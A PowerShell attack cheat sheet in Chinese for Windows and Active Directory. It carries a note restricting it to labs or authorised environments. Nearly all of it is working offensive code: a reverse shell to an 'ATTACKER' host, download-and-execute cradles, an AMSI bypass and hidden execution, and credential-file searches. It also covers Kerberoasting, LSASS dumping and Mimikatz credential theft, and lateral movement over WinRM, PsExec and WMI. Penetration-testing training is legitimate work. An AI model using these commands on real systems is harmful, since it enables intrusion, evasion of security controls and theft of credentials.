# PowerShell 攻擊指令速查

> 僅供本 lab 或明確授權的環境使用。Windows / Active Directory 情境。

## 反向 shell / 執行

```powershell
# 基本 TCP 反向 shell
$c=New-Object Net.Sockets.TCPClient("ATTACKER",4444);$s=$c.GetStream();
[byte[]]$b=0..65535|%{0};$w=New-Object IO.StreamWriter($s);
while(($i=$s.Read($b,0,$b.Length)) -ne 0){
  $d=(New-Object IO.StreamReader($b,0,$i)).ReadToEnd();
  $r=(iex $d 2>&1|Out-String);
  $w.Write($r+"PS> ");$w.Flush()
};$c.Close()
```

攻擊端：`rlwrap nc -lvnp 4444`

## 下載與執行

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER:8000/run.ps1')
Invoke-WebRequest http://ATTACKER:8000/tool.exe -OutFile C:\Temp\tool.exe
(New-Object Net.WebClient).DownloadFile('http://ATTACKER:8000/x.exe','C:\Temp\x.exe')
```

## 繞過與隱匿（教學用）

```powershell
powershell -ep bypass -nop -w hidden -c "IEX(...)"
# AMSI bypass（示意，實際版本常被更新）
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

## 列舉

```powershell
whoami /all
Get-LocalUser
Get-LocalGroupMember Administrators
systeminfo
Get-Process
Get-NetTCPConnection -State Listen
Get-Service
Get-ChildItem C:\Users -Recurse -Include *.kdbx,*.txt,*.config -ErrorAction SilentlyContinue
```

## Active Directory（需 RSAT / AD 模組）

```powershell
# 網域資訊
Get-ADDomain
Get-ADUser -Filter * -Properties * | Select SamAccountName,Description
Get-ADGroupMember "Domain Admins"
# Kerberoast
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
Invoke-Kerberoast -OutputFormat Hashcat   # PowerView
# PowerView 常見
. .\PowerView.ps1
Get-DomainUser -SPN
Find-LocalAdminAccess
Invoke-ShareFinder
```

## 憑證

```powershell
# dump LSASS（需管理員，示意）
rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Temp\lsass.dmp full
# Mimikatz
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

## C2 / 橫向移動

```powershell
# WinRM
Enter-PSSession -ComputerName HOST -Credential DOMAIN\user
Invoke-Command -ComputerName HOST -ScriptBlock { whoami }
# PsExec（Sysinternals）
.\PsExec.exe \\HOST -u DOMAIN\user -p pass cmd.exe
# WMI
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c calc"
```

## 其他 shell 變體

- `cmd`: 見 cmd.md
- `PowerShell` 從 cmd 啟動：`powershell -c ...`
- `WSL`：`wsl.exe bash -c '...'`
